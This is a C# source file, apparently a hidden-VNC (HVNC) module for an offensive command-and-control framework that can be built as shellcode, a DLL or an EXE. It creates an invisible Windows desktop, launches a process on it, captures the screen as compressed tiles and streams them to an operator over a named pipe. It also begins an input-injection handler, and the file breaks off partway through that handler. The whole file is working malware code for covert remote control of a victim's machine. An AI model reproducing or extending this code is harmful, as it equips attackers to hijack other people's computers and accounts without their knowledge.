using System;
using System.Collections.Generic;
using System.IO;
using System.IO.Compression;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using ExecUnitUtils;

namespace HvncCommandExecUnit
{
    // ----------------------------------------------------------------
    //  P/Invoke declarations
    // ----------------------------------------------------------------
    internal static class Native
    {
        // Desktop
        [DllImport("user32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        public static extern IntPtr CreateDesktopW(string lpszDesktop, IntPtr lpszDevice,
            IntPtr pDevmode, uint dwFlags, uint dwDesiredAccess, IntPtr lpsa);

        [DllImport("user32.dll", SetLastError = true)]
        public static extern bool CloseDesktop(IntPtr hDesktop);

        [DllImport("user32.dll", SetLastError = true)]
        public static extern bool SetThreadDesktop(IntPtr hDesktop);

        [DllImport("user32.dll", SetLastError = true)]
        public static extern IntPtr GetThreadDesktop(uint dwThreadId);

        [DllImport("user32.dll", SetLastError = true)]
        public static extern bool SwitchDesktop(IntPtr hDesktop);

        [DllImport("user32.dll", SetLastError = true)]
        public static extern IntPtr OpenInputDesktop(uint dwFlags, bool fInherit, uint dwDesiredAccess);

        [DllImport("user32.dll")]
        public static extern IntPtr GetShellWindow();

        [DllImport("kernel32.dll")]
        public static extern uint GetCurrentThreadId();

        // Process
        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
        public static extern bool CreateProcessW(string lpApplicationName, string lpCommandLine,
            IntPtr lpProcessAttributes, IntPtr lpThreadAttributes, bool bInheritHandles,
            uint dwCreationFlags, IntPtr lpEnvironment, string lpCurrentDirectory,
            ref STARTUPINFOW lpStartupInfo, out PROCESS_INFORMATION lpProcessInformation);

        [DllImport("kernel32.dll")]
        public static extern bool CloseHandle(IntPtr hObject);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern IntPtr OpenProcess(uint dwDesiredAccess, bool bInheritHandle, uint dwProcessId);

        [DllImport("kernel32.dll")]
        public static extern bool TerminateProcess(IntPtr hProcess, uint uExitCode);

        [DllImport("kernel32.dll", SetLastError = true)]
        public static extern IntPtr VirtualAllocEx(IntPtr hProcess, IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);

        [DllImport("kernel32.dll")]
        public static extern bool VirtualFreeEx(IntPtr hProcess, IntPtr lpAddress, uint dwSize, uint dwFreeType);

        [DllImport("kernel32.dll")]
        public static extern bool WriteProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, uint nSize, out int lpNumberOfBytesWritten);

        [DllImport("kernel32.dll")]
        public static extern bool ReadProcessMemory(IntPtr hProcess, IntPtr lpBaseAddress, byte[] lpBuffer, uint nSize, out int lpNumberOfBytesRead);

        public const uint PROCESS_VM_OPERATION = 0x0008;
        public const uint PROCESS_VM_READ = 0x0010;
        public const uint PROCESS_VM_WRITE = 0x0020;
        public const uint MEM_COMMIT = 0x1000;
        public const uint MEM_RELEASE = 0x8000;
        public const uint PAGE_READWRITE = 0x04;

        // GDI / Screen
        [DllImport("user32.dll", CharSet = CharSet.Unicode)]
        public static extern IntPtr FindWindowW(string lpClassName, string lpWindowName);

        [DllImport("user32.dll", CharSet = CharSet.Unicode)]
        public static extern IntPtr FindWindowExW(IntPtr hWndParent, IntPtr hWndChildAfter, string lpszClass, string lpszWindow);

        [DllImport("user32.dll")]
        public static extern int GetSystemMetrics(int nIndex);

        [DllImport("user32.dll")]
        public static extern IntPtr GetDC(IntPtr hWnd);

        [DllImport("user32.dll")]
        public static extern IntPtr GetWindowDC(IntPtr hWnd);

        [DllImport("user32.dll")]
        public static extern int ReleaseDC(IntPtr hWnd, IntPtr hDC);

        [DllImport("gdi32.dll")]
        public static extern IntPtr CreateCompatibleDC(IntPtr hdc);

        [DllImport("gdi32.dll")]
        public static extern bool DeleteDC(IntPtr hdc);

        [DllImport("gdi32.dll")]
        public static extern IntPtr CreateCompatibleBitmap(IntPtr hdc, int nWidth, int nHeight);

        [DllImport("gdi32.dll")]
        public static extern bool DeleteObject(IntPtr hObject);

        [DllImport("gdi32.dll")]
        public static extern IntPtr SelectObject(IntPtr hdc, IntPtr hgdiobj);

        [DllImport("gdi32.dll")]
        public static extern bool BitBlt(IntPtr hdcDest, int nXDest, int nYDest, int nWidth, int nHeight,
            IntPtr hdcSrc, int nXSrc, int nYSrc, uint dwRop);

        [DllImport("gdi32.dll")]
        public static extern int GetDIBits(IntPtr hdc, IntPtr hbmp, uint uStartScan, uint cScanLines,
            byte[] lpvBits, ref BITMAPINFO lpbi, uint uUsage);

        [DllImport("gdi32.dll")]
        public static extern bool PatBlt(IntPtr hdc, int x, int y, int w, int h, uint rop);

        [DllImport("user32.dll")]
        public static extern bool PrintWindow(IntPtr hwnd, IntPtr hdcBlt, uint nFlags);

        // Window enumeration / info
        public delegate bool EnumWindowsProc(IntPtr hWnd, IntPtr lParam);

        [DllImport("user32.dll")]
        public static extern bool EnumDesktopWindows(IntPtr hDesktop, EnumWindowsProc lpfn, IntPtr lParam);

        [DllImport("user32.dll")]
        public static extern bool IsWindowVisible(IntPtr hWnd);

        [DllImport("user32.dll")]
        public static extern bool IsIconic(IntPtr hWnd);

        [DllImport("user32.dll")]
        public static extern bool IsZoomed(IntPtr hWnd);

        [DllImport("user32.dll")]
        public static extern bool IsWindow(IntPtr hWnd);

        [DllImport("user32.dll")]
        public static extern bool GetWindowRect(IntPtr hWnd, out RECT lpRect);

        [DllImport("user32.dll", CharSet = CharSet.Unicode)]
        public static extern int GetClassNameW(IntPtr hWnd, StringBuilder lpClassName, int nMaxCount);

        [DllImport("user32.dll")]
        public static extern IntPtr GetParent(IntPtr hWnd);

        [DllImport("user32.dll")]
        public static extern IntPtr GetAncestor(IntPtr hWnd, uint gaFlags);

        [DllImport("user32.dll")]
        public static extern uint GetWindowThreadProcessId(IntPtr hWnd, out uint lpdwProcessId);

        [DllImport("user32.dll")]
        public static extern uint GetWindowThreadProcessId(IntPtr hWnd, IntPtr lpdwProcessId);

        // Input
        [DllImport("user32.dll")]
        public static extern bool PostMessageW(IntPtr hWnd, uint Msg, IntPtr wParam, IntPtr lParam);

        [DllImport("user32.dll")]
        public static extern IntPtr SendMessageW(IntPtr hWnd, uint Msg, IntPtr wParam, IntPtr lParam);

        [DllImport("user32.dll")]
        public static extern bool ScreenToClient(IntPtr hWnd, ref POINT lpPoint);

        [DllImport("user32.dll")]
        public static extern IntPtr ChildWindowFromPointEx(IntPtr hWndParent, POINT pt, uint uFlags);

        [DllImport("user32.dll")]
        public static extern bool BringWindowToTop(IntPtr hWnd);

        [DllImport("user32.dll")]
        public static extern bool SetForegroundWindow(IntPtr hWnd);

        [DllImport("user32.dll")]
        public static extern IntPtr SetActiveWindow(IntPtr hWnd);

        [DllImport("user32.dll")]
        public static extern IntPtr SetFocus(IntPtr hWnd);

        [DllImport("user32.dll")]
        public static extern IntPtr GetFocus();

        [DllImport("user32.dll")]
        public static extern bool AttachThreadInput(uint idAttach, uint idAttachTo, bool fAttach);

        [DllImport("user32.dll")]
        public static extern bool SetWindowPos(IntPtr hWnd, IntPtr hWndInsertAfter,
            int X, int Y, int cx, int cy, uint uFlags);

        [DllImport("user32.dll")]
        public static extern int GetWindowLongW(IntPtr hWnd, int nIndex);

        [DllImport("user32.dll")]
        public static extern uint GetDpiForWindow(IntPtr hWnd);

        [DllImport("user32.dll", CharSet = CharSet.Unicode)]
        public static extern short VkKeyScanW(char ch);

        [DllImport("user32.dll")]
        public static extern uint MapVirtualKeyW(uint uCode, uint uMapType);

        [DllImport("user32.dll")]
        public static extern bool GetKeyboardState(byte[] lpKeyState);

        [DllImport("user32.dll")]
        public static extern bool SetKeyboardState(byte[] lpKeyState);

        [DllImport("user32.dll")]
        public static extern bool GetGUIThreadInfo(uint idThread, ref GUITHREADINFO lpgui);

        [DllImport("user32.dll")]
        public static extern int GetMenuItemCount(IntPtr hMenu);

        [DllImport("user32.dll")]
        public static extern bool GetMenuItemRect(IntPtr hWnd, IntPtr hMenu, uint uItem, out RECT lprcItem);

        [DllImport("kernel32.dll")]
        public static extern void Sleep(uint dwMilliseconds);

        // Registry
        [DllImport("advapi32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        public static extern int RegOpenKeyExW(IntPtr hKey, string subKey, uint options, int samDesired, out IntPtr phkResult);

        [DllImport("advapi32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        public static extern int RegQueryValueExW(IntPtr hKey, string valueName, IntPtr reserved, ref int type, ref int data, ref int dataSize);

        [DllImport("advapi32.dll", CharSet = CharSet.Unicode, SetLastError = true)]
        public static extern int RegSetValueExW(IntPtr hKey, string valueName, int reserved, int type, ref int data, int dataSize);

        [DllImport("advapi32.dll", SetLastError = true)]
        public static extern int RegCloseKey(IntPtr hKey);

        public static readonly IntPtr HKEY_CURRENT_USER = new IntPtr(unchecked((int)0x80000001));

        // Constants
        public const uint GENERIC_ALL = 0x10000000;
        public const uint DESKTOP_ALL_ACCESS = 0x01FF;
        public const uint PROCESS_TERMINATE = 0x0001;
        public const int SM_CXSCREEN = 0;
        public const int SM_CYSCREEN = 1;
        public const int SM_CXSIZE = 30;
        public const int SM_CYSIZE = 31;
        public const uint SRCCOPY = 0x00CC0020;
        public const uint BLACKNESS = 0x00000042;
        public const uint DIB_RGB_COLORS = 0;
        public const int BI_RGB = 0;
        public const uint PW_RENDERFULLCONTENT = 2;
        public const uint CWP_SKIPINVISIBLE = 0x0001;
        public const uint CWP_SKIPDISABLED = 0x0002;
        public const uint GA_ROOT = 2;
        public const uint SWP_NOSIZE = 0x0001;
        public const uint SWP_NOZORDER = 0x0004;
        public const uint SWP_NOACTIVATE = 0x0010;
        public const int GWL_STYLE = -16;

        // Window messages
        public const uint WM_MOUSEMOVE = 0x0200;
        public const uint WM_LBUTTONDOWN = 0x0201;
        public const uint WM_LBUTTONUP = 0x0202;
        public const uint WM_LBUTTONDBLCLK = 0x0203;
        public const uint WM_RBUTTONDOWN = 0x0204;
        public const uint WM_RBUTTONUP = 0x0205;
        public const uint WM_MBUTTONDOWN = 0x0207;
        public const uint WM_MBUTTONUP = 0x0208;
        public const uint WM_MOUSEWHEEL = 0x020A;
        public const uint WM_CONTEXTMENU = 0x007B;
        public const uint WM_SYSCOMMAND = 0x0112;
        public const uint WM_KEYDOWN = 0x0100;
        public const uint WM_KEYUP = 0x0101;
        public const uint WM_CHAR = 0x0102;
        public const uint WM_ACTIVATE = 0x0006;
        public const uint WM_MOUSEACTIVATE = 0x0021;
        public const uint WM_NCHITTEST = 0x0084;
        public const uint WM_SETCURSOR = 0x0020;
        public const uint WM_COPY = 0x0301;
        public const uint WM_PASTE = 0x0302;
        public const uint WM_CUT = 0x0300;
        public const uint WM_UNDO = 0x0304;
        public const uint EM_SETSEL = 0x00B1;
        public const uint MN_GETHMENU = 0x01E1;
        public const uint MN_SELECTITEM = 0x01E5;

        public const int MK_LBUTTON = 0x0001;
        public const int MK_RBUTTON = 0x0002;
        public const int MK_MBUTTON = 0x0010;
        public const int WHEEL_DELTA = 120;
        public const int VK_RETURN = 0x0D;
        public const int HT_CLOSE = 20;
        public const int HT_MINBUTTON = 8;
        public const int HT_MAXBUTTON = 9;
        public const int SC_CLOSE = 0xF060;
        public const int SC_MINIMIZE = 0xF020;
        public const int SC_MAXIMIZE = 0xF030;
        public const int SC_RESTORE = 0xF120;
        public const int SC_TASKLIST = 0xF130;

        // ListView messages for desktop icon interaction
        public const uint LVM_FIRST = 0x1000;
        public const uint LVM_GETITEMCOUNT = LVM_FIRST + 4;
        public const uint LVM_GETITEMPOSITION = LVM_FIRST + 16;
        public const uint LVM_GETITEMW = LVM_FIRST + 75;
        public const uint LVM_HITTEST = LVM_FIRST + 18;

        // Structures
        [StructLayout(LayoutKind.Sequential)]
        public struct RECT
        {
            public int Left, Top, Right, Bottom;
        }

        [StructLayout(LayoutKind.Sequential)]
        public struct POINT
        {
            public int X, Y;
            public POINT(int x, int y) { X = x; Y = y; }
        }

        [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
        public struct STARTUPINFOW
        {
            public uint cb;
            public string lpReserved;
            public string lpDesktop;
            public string lpTitle;
            public uint dwX, dwY, dwXSize, dwYSize;
            public uint dwXCountChars, dwYCountChars;
            public uint dwFillAttribute;
            public uint dwFlags;
            public ushort wShowWindow;
            public ushort cbReserved2;
            public IntPtr lpReserved2;
            public IntPtr hStdInput, hStdOutput, hStdError;
        }

        [StructLayout(LayoutKind.Sequential)]
        public struct PROCESS_INFORMATION
        {
            public IntPtr hProcess, hThread;
            public uint dwProcessId, dwThreadId;
        }

        [StructLayout(LayoutKind.Sequential)]
        public struct BITMAPINFOHEADER
        {
            public uint biSize;
            public int biWidth, biHeight;
            public ushort biPlanes, biBitCount;
            public uint biCompression, biSizeImage;
            public int biXPelsPerMeter, biYPelsPerMeter;
            public uint biClrUsed, biClrImportant;
        }

        [StructLayout(LayoutKind.Sequential)]
        public struct BITMAPINFO
        {
            public BITMAPINFOHEADER bmiHeader;
            // bmiColors is unused for 32bpp BI_RGB
        }

        [StructLayout(LayoutKind.Sequential)]
        public struct GUITHREADINFO
        {
            public uint cbSize;
            public uint flags;
            public IntPtr hwndActive, hwndFocus, hwndCapture;
            public IntPtr hwndMenuOwner, hwndMoveSize, hwndCaret;
            public RECT rcCaret;
        }
    }

    // ----------------------------------------------------------------
    //  HVNC configuration parsed from the pipe payload
    // ----------------------------------------------------------------
    internal sealed class HvncConfig
    {
        public int TileSize;
        public string ProcessName;

        public static HvncConfig Parse(byte[] data)
        {
            if (data == null || data.Length < 4)
                throw new ArgumentException("Configuration payload too short.");
            int tileSize = BitConverter.ToUInt16(data, 0);
            int procLen = BitConverter.ToUInt16(data, 2);
            if (tileSize < 32 || tileSize > 128)
                throw new ArgumentException("tile_size out of range 32..128");
            if (4 + procLen > data.Length)
                throw new ArgumentException("process name length exceeds payload");
            string proc = procLen > 0
                ? Encoding.UTF8.GetString(data, 4, procLen)
                : "explorer.exe";
            return new HvncConfig { TileSize = tileSize, ProcessName = proc };
        }
    }

    // ----------------------------------------------------------------
    //  Hidden desktop session state
    // ----------------------------------------------------------------
    internal sealed class HvncSession
    {
        public IntPtr HDesktop;
        public IntPtr HOrigDesktop;
        public string DesktopName;
        public uint ExplorerPid;
        public IntPtr ProgmanHwnd;
        public IntPtr TrayHwnd;
        public IntPtr ShellDefViewHwnd;
        public IntPtr DesktopListViewHwnd;

        public byte[] PrevPixels;
        public int PrevWidth, PrevHeight;
        public int FrameCount;

        public volatile bool StopRequested;
        public volatile IntPtr LastClickedHwnd;
        public int ForcedFullFrames;
        public int LastFullAt;
    }

    // ----------------------------------------------------------------
    //  Main program — entry point for shellcode / DLL / EXE
    // ----------------------------------------------------------------
    public static class Program
    {
        private const string PipeNamePlaceholder = "QQQWWWEEE";
        private const int MAX_FRAME_BYTES = 10_000_000;

        public static void start(string[] args)
        {
            Main(args);
        }

        private static int Main(string[] args)
        {
#if TUONI_SHELLCODE
            string pipeName = PipeNamePlaceholder;
#else
            if (args == null || args.Length != 1 || string.IsNullOrWhiteSpace(args[0]))
                return 1;
            string pipeName = args[0];
#endif
            HvncSession session = new HvncSession();
            CommunicationNamedPipesCommand pipe = null;
            bool succeeded = false;
            int exitCode = 1;
            try
            {
                pipe = new CommunicationNamedPipesCommand(pipeName,
                    data => OnUpdate(session, pipe, data),
                    () => { session.StopRequested = true; });

                byte[] configuration = pipe.Connect(10000);
                if (configuration == null)
                    throw new IOException("Unable to receive command configuration.");

                HvncConfig config = HvncConfig.Parse(configuration);

                // Enable ongoing results and cooperative stop
                pipe.sendConf_ongoingResult();
                pipe.sendConf_stopWait(30000);

                Execute(pipe, config, session);
                succeeded = true;
            }
            catch (Exception error)
            {
                if (pipe != null)
                {
                    try { pipe.sendError(Encoding.UTF8.GetBytes(error.Message)); }
                    catch (Exception) { }
                }
            }
            finally
            {
                CleanupDesktop(session);
                if (pipe != null)
                {
                    try
                    {
                        bool reported = succeeded
                            ? pipe.sendReturnSuccess()
                            : pipe.sendReturnFailed();
                        exitCode = succeeded && reported ? 0 : 1;
                    }
                    catch (Exception) { exitCode = 1; }
                    finally
                    {
                        try { pipe.Dispose(); } catch (Exception) { }
                    }
                }
            }
            return exitCode;
        }

        // ----------------------------------------------------------------
        //  Desktop setup
        // ----------------------------------------------------------------
        private static void Execute(CommunicationNamedPipesCommand pipe, HvncConfig config, HvncSession session)
        {
            session.HOrigDesktop = Native.GetThreadDesktop(Native.GetCurrentThreadId());

            // Capture real desktop shell handles BEFORE switching
            session.ProgmanHwnd = Native.FindWindowW("Progman", null);
            session.TrayHwnd = Native.FindWindowW("Shell_TrayWnd", null);
            if (session.ProgmanHwnd != IntPtr.Zero)
            {
                session.ShellDefViewHwnd = Native.FindWindowExW(session.ProgmanHwnd, IntPtr.Zero, "SHELLDLL_DefView", null);
                if (session.ShellDefViewHwnd != IntPtr.Zero)
                    session.DesktopListViewHwnd = Native.FindWindowExW(session.ShellDefViewHwnd, IntPtr.Zero, "SysListView32", null);
            }

            string desktopName = "HVNC_" + new Random().Next(10000, 99999);
            session.DesktopName = desktopName;

            IntPtr hDesktop = Native.CreateDesktopW(desktopName, IntPtr.Zero, IntPtr.Zero, 0,
                Native.DESKTOP_ALL_ACCESS, IntPtr.Zero);
            if (hDesktop == IntPtr.Zero)
                throw new InvalidOperationException("Failed to create hidden desktop");
            session.HDesktop = hDesktop;

            // Launch the configured process on the hidden desktop
            var si = new Native.STARTUPINFOW();
            si.cb = (uint)Marshal.SizeOf(typeof(Native.STARTUPINFOW));
            si.lpDesktop = desktopName;
            Native.PROCESS_INFORMATION pi;

            if (Native.CreateProcessW(null, config.ProcessName, IntPtr.Zero, IntPtr.Zero,
                false, 0, IntPtr.Zero, null, ref si, out pi))
            {
                session.ExplorerPid = pi.dwProcessId;
                Native.CloseHandle(pi.hProcess);
                Native.CloseHandle(pi.hThread);
            }

            // Send status
            string statusJson = "{\"t\":\"status\",\"msg\":\"Hidden desktop created: " + desktopName + "\"}";
            pipe.sendResult(Encoding.UTF8.GetBytes(statusJson));

            // Give the launched process time to initialize
            Native.Sleep(5000);
            session.LastFullAt = Environment.TickCount;

            // Capture loop
            while (!session.StopRequested)
            {
                try
                {
                    string frameJson = CaptureFrame(session, config.TileSize);
                    if (frameJson != null)
                    {
                        if (!pipe.sendResult(Encoding.UTF8.GetBytes(frameJson)))
                            break; // Pipe broken
                    }
                }
                catch (Exception)
                {
                    // Capture errors are non-fatal; try again next frame
                }
                Native.Sleep(300); // ~3 fps
            }
        }

        // ----------------------------------------------------------------
        //  Screen capture with dirty-rect detection
        // ----------------------------------------------------------------
        private static string CaptureFrame(HvncSession session, int tileSize)
        {
            // We must do desktop operations on the current thread
            if (!Native.SetThreadDesktop(session.HDesktop))
                return null;

            try
            {
                int width = Native.GetSystemMetrics(Native.SM_CXSCREEN);
                int height = Native.GetSystemMetrics(Native.SM_CYSCREEN);
                if (width <= 0 || height <= 0)
                    return null;

                IntPtr hScreenDC = Native.GetDC(IntPtr.Zero);
                if (hScreenDC == IntPtr.Zero) return null;

                IntPtr hMemDC = IntPtr.Zero;
                IntPtr hBitmap = IntPtr.Zero;
                IntPtr oldBitmap = IntPtr.Zero;

                try
                {
                    hMemDC = Native.CreateCompatibleDC(hScreenDC);
                    if (hMemDC == IntPtr.Zero) return null;

                    hBitmap = Native.CreateCompatibleBitmap(hScreenDC, width, height);
                    if (hBitmap == IntPtr.Zero) return null;

                    oldBitmap = Native.SelectObject(hMemDC, hBitmap);
                    if (oldBitmap == IntPtr.Zero) return null;

                    // Paint real desktop background (Progman = wallpaper + icons)
                    bool bgPainted = false;
                    if (session.ProgmanHwnd != IntPtr.Zero)
                    {
                        Native.SetThreadDesktop(session.HOrigDesktop);
                        IntPtr bgDC = Native.CreateCompatibleDC(hScreenDC);
                        if (bgDC != IntPtr.Zero)
                        {
                            IntPtr bgBmp = Native.CreateCompatibleBitmap(hScreenDC, width, height);
                            if (bgBmp != IntPtr.Zero)
                            {
                                IntPtr oldBg = Native.SelectObject(bgDC, bgBmp);
                                if (Native.PrintWindow(session.ProgmanHwnd, bgDC, Native.PW_RENDERFULLCONTENT))
                                {
                                    Native.BitBlt(hMemDC, 0, 0, width, height, bgDC, 0, 0, Native.SRCCOPY);
                                    bgPainted = true;
                                }
                                Native.SelectObject(bgDC, oldBg);
                                Native.DeleteObject(bgBmp);
                            }
                            Native.DeleteDC(bgDC);
                        }
                        Native.SetThreadDesktop(session.HDesktop);
                    }
                    if (!bgPainted)
                        Native.PatBlt(hMemDC, 0, 0, width, height, Native.BLACKNESS);

                    // Paint real taskbar at bottom of frame
                    if (session.TrayHwnd != IntPtr.Zero)
                    {
                        Native.SetThreadDesktop(session.HOrigDesktop);
                        Native.RECT trayRect;
                        Native.GetWindowRect(session.TrayHwnd, out trayRect);
                        int tw = trayRect.Right - trayRect.Left;
                        int th = trayRect.Bottom - trayRect.Top;
                        if (tw > 0 && th > 0)
                        {
                            IntPtr tDC = Native.CreateCompatibleDC(hScreenDC);
                            if (tDC != IntPtr.Zero)
                            {
                                IntPtr tBmp = Native.CreateCompatibleBitmap(hScreenDC, tw, th);
                                if (tBmp != IntPtr.Zero)
                                {
                                    IntPtr oldT = Native.SelectObject(tDC, tBmp);
                                    if (Native.PrintWindow(session.TrayHwnd, tDC, Native.PW_RENDERFULLCONTENT))
                                        Native.BitBlt(hMemDC, 0, height - th, tw, th, tDC, 0, 0, Native.SRCCOPY);
                                    Native.SelectObject(tDC, oldT);
                                    Native.DeleteObject(tBmp);
                                }
                                Native.DeleteDC(tDC);
                            }
                        }
                        Native.SetThreadDesktop(session.HDesktop);
                    }

                    // Enumerate visible windows and paint them back-to-front
                    var windows = new List<KeyValuePair<IntPtr, Native.RECT>>();
                    var menuWindows = new List<KeyValuePair<IntPtr, Native.RECT>>();
                    Native.EnumDesktopWindows(session.HDesktop, (hwnd, lp) =>
                    {
                        if (Native.IsWindowVisible(hwnd) && !Native.IsIconic(hwnd))
                        {
                            Native.RECT rc;
                            Native.GetWindowRect(hwnd, out rc);
                            if (IsMenuWindow(hwnd))
                                menuWindows.Add(new KeyValuePair<IntPtr, Native.RECT>(hwnd, rc));
                            else
                                windows.Add(new KeyValuePair<IntPtr, Native.RECT>(hwnd, rc));
                        }
                        return true;
                    }, IntPtr.Zero);

                    // Paint back-to-front (last enumerated = bottom of Z-order)
                    for (int i = windows.Count - 1; i >= 0; i--)
                    {
                        var w = windows[i];
                        int ww = w.Value.Right - w.Value.Left;
                        int wh = w.Value.Bottom - w.Value.Top;
                        if (ww <= 0 || wh <= 0) continue;

                        IntPtr wDC = Native.CreateCompatibleDC(hScreenDC);
                        if (wDC == IntPtr.Zero) continue;
                        IntPtr wBmp = Native.CreateCompatibleBitmap(hScreenDC, ww, wh);
                        if (wBmp != IntPtr.Zero)
                        {
                            IntPtr oldWBmp = Native.SelectObject(wDC, wBmp);
                            if (oldWBmp != IntPtr.Zero)
                            {
                                if (Native.PrintWindow(w.Key, wDC, Native.PW_RENDERFULLCONTENT))
                                {
                                    Native.BitBlt(hMemDC, w.Value.Left, w.Value.Top, ww, wh,
                                        wDC, 0, 0, Native.SRCCOPY);
                                }
                                Native.SelectObject(wDC, oldWBmp);
                            }
                            Native.DeleteObject(wBmp);
                        }
                        Native.DeleteDC(wDC);
                    }

                    // Paint menu windows last (on top) using GetWindowDC like Clockwork
                    for (int i = menuWindows.Count - 1; i >= 0; i--)
                    {
                        var w = menuWindows[i];
                        int ww = w.Value.Right - w.Value.Left;
                        int wh = w.Value.Bottom - w.Value.Top;
                        if (ww <= 0 || wh <= 0) continue;
                        IntPtr menuDC = Native.GetWindowDC(w.Key);
                        if (menuDC != IntPtr.Zero)
                        {
                            Native.BitBlt(hMemDC, w.Value.Left, w.Value.Top, ww, wh,
                                menuDC, 0, 0, Native.SRCCOPY);
                            Native.ReleaseDC(w.Key, menuDC);
                        }
                    }

                    // Extract pixels
                    int pixelSize = width * height * 4;
                    byte[] pixels = new byte[pixelSize];

                    // Deselect bitmap before GetDIBits
                    Native.SelectObject(hMemDC, oldBitmap);
                    oldBitmap = IntPtr.Zero;

                    var bmi = new Native.BITMAPINFO();
                    bmi.bmiHeader.biSize = (uint)Marshal.SizeOf(typeof(Native.BITMAPINFOHEADER));
                    bmi.bmiHeader.biWidth = width;
                    bmi.bmiHeader.biHeight = -height; // top-down
                    bmi.bmiHeader.biPlanes = 1;
                    bmi.bmiHeader.biBitCount = 32;
                    bmi.bmiHeader.biCompression = Native.BI_RGB;

                    int lines = Native.GetDIBits(hMemDC, hBitmap, 0, (uint)height, pixels, ref bmi,
                        Native.DIB_RGB_COLORS);
                    if (lines != height)
                        return null;

                    // Determine full vs diff
                    int now = Environment.TickCount;
                    bool isFullFrame = session.PrevPixels == null ||
                                       session.PrevWidth != width ||
                                       session.PrevHeight != height ||
                                       (now - session.LastFullAt) >= 5000 ||
                                       session.ForcedFullFrames > 0;
                    if (session.ForcedFullFrames > 0) session.ForcedFullFrames--;

                    int tilesX = (width + tileSize - 1) / tileSize;
                    int tilesY = (height + tileSize - 1) / tileSize;

                    var tileEntries = new List<string>();
                    int totalCompressed = 0;

                    for (int ty = 0; ty < tilesY && totalCompressed < MAX_FRAME_BYTES; ty++)
                    {
                        for (int tx = 0; tx < tilesX && totalCompressed < MAX_FRAME_BYTES; tx++)
                        {
                            int tileX = tx * tileSize;
                            int tileY = ty * tileSize;
                            int tileW = Math.Min(tileSize, width - tileX);
                            int tileH = Math.Min(tileSize, height - tileY);

                            bool changed = isFullFrame;
                            if (!changed)
                            {
                                for (int row = 0; row < tileH && !changed; row++)
                                {
                                    int offset = ((tileY + row) * width + tileX) * 4;
                                    int rowBytes = tileW * 4;
                                    for (int b = 0; b < rowBytes; b++)
                                    {
                                        if (pixels[offset + b] != session.PrevPixels[offset + b])
                                        {
                                            changed = true;
                                            break;
                                        }
                                    }
                                }
                            }
                            if (!changed) continue;

                            // Extract BGRA tile bytes
                            byte[] tileData = new byte[tileW * tileH * 4];
                            int pos = 0;
                            for (int row = 0; row < tileH; row++)
                            {
                                int srcOff = ((tileY + row) * width + tileX) * 4;
                                Buffer.BlockCopy(pixels, srcOff, tileData, pos, tileW * 4);
                                pos += tileW * 4;
                            }

                            // Compress with raw deflate
                            string encoded;
                            using (var ms = new MemoryStream())
                            {
                                using (var ds = new DeflateStream(ms, CompressionLevel.Fastest, true))
                                {
                                    ds.Write(tileData, 0, tileData.Length);
                                }
                                encoded = Convert.ToBase64String(ms.ToArray());
                            }
                            totalCompressed += encoded.Length;

                            tileEntries.Add(string.Format(
                                "{{\"x\":{0},\"y\":{1},\"w\":{2},\"h\":{3},\"d\":\"{4}\"}}",
                                tileX, tileY, tileW, tileH, encoded));
                        }
                    }

                    // Update prev pixels only for tiles we sent
                    if (session.PrevPixels == null || session.PrevPixels.Length != pixelSize ||
                        session.PrevWidth != width || session.PrevHeight != height)
                    {
                        session.PrevPixels = new byte[pixelSize];
                    }
                    // Copy pixels for the tiles we sent so unsent tiles remain dirty
                    foreach (string entry in tileEntries)
                    {
                        // Parse x,y,w,h from the entry we just built
                        // Format: {"x":X,"y":Y,"w":W,"h":H,"d":"..."}
                        int xIdx = entry.IndexOf("\"x\":", StringComparison.Ordinal) + 4;
                        int xEnd = entry.IndexOf(',', xIdx);
                        int yIdx = entry.IndexOf("\"y\":", StringComparison.Ordinal) + 4;
                        int yEnd = entry.IndexOf(',', yIdx);
                        int wIdx = entry.IndexOf("\"w\":", StringComparison.Ordinal) + 4;
                        int wEnd = entry.IndexOf(',', wIdx);
                        int hIdx = entry.IndexOf("\"h\":", StringComparison.Ordinal) + 4;
                        int hEnd = entry.IndexOf(',', hIdx);
                        int ex = int.Parse(entry.Substring(xIdx, xEnd - xIdx));
                        int ey = int.Parse(entry.Substring(yIdx, yEnd - yIdx));
                        int ew = int.Parse(entry.Substring(wIdx, wEnd - wIdx));
                        int eh = int.Parse(entry.Substring(hIdx, hEnd - hIdx));
                        for (int row = 0; row < eh; row++)
                        {
                            int off = ((ey + row) * width + ex) * 4;
                            Buffer.BlockCopy(pixels, off, session.PrevPixels, off, ew * 4);
                        }
                    }
                    session.PrevWidth = width;
                    session.PrevHeight = height;
                    session.FrameCount++;
                    if (isFullFrame) session.LastFullAt = Environment.TickCount;

                    if (tileEntries.Count == 0)
                        return null;

                    string frameType = isFullFrame ? "full" : "diff";
                    var sb = new StringBuilder();
                    sb.Append("{\"t\":\"").Append(frameType).Append("\",\"w\":")
                      .Append(width).Append(",\"h\":").Append(height)
                      .Append(",\"tiles\":[");
                    for (int i = 0; i < tileEntries.Count; i++)
                    {
                        if (i > 0) sb.Append(',');
                        sb.Append(tileEntries[i]);
                    }
                    sb.Append("]}");
                    return sb.ToString();
                }
                finally
                {
                    if (oldBitmap != IntPtr.Zero && hMemDC != IntPtr.Zero)
                        Native.SelectObject(hMemDC, oldBitmap);
                    if (hBitmap != IntPtr.Zero) Native.DeleteObject(hBitmap);
                    if (hMemDC != IntPtr.Zero) Native.DeleteDC(hMemDC);
                    Native.ReleaseDC(IntPtr.Zero, hScreenDC);
                }
            }
            finally
            {
                // Always restore original desktop for this thread
                Native.SetThreadDesktop(session.HOrigDesktop);
            }
        }

        // ----------------------------------------------------------------
        //  Update handler (mouse / keyboard / launch)
        // ----------------------------------------------------------------
        private static void OnUpdate(HvncSession session, CommunicationNamedPipesCommand pipe, byte[] data)
        {
            if (data == null || data.Length == 0) return;
            string json;
            try { json = Encoding.UTF8.GetString(data); }
            catch { return; }

            string updateType = JsonField(json, "type");
            if (updateType == null) return;

            // Run input injection on a dedicated thread so SetThreadDesktop works
            Thread t = new Thread(() =>
            {
                try
                {
                    switch (updateType)
                    {
                        case "mouse":
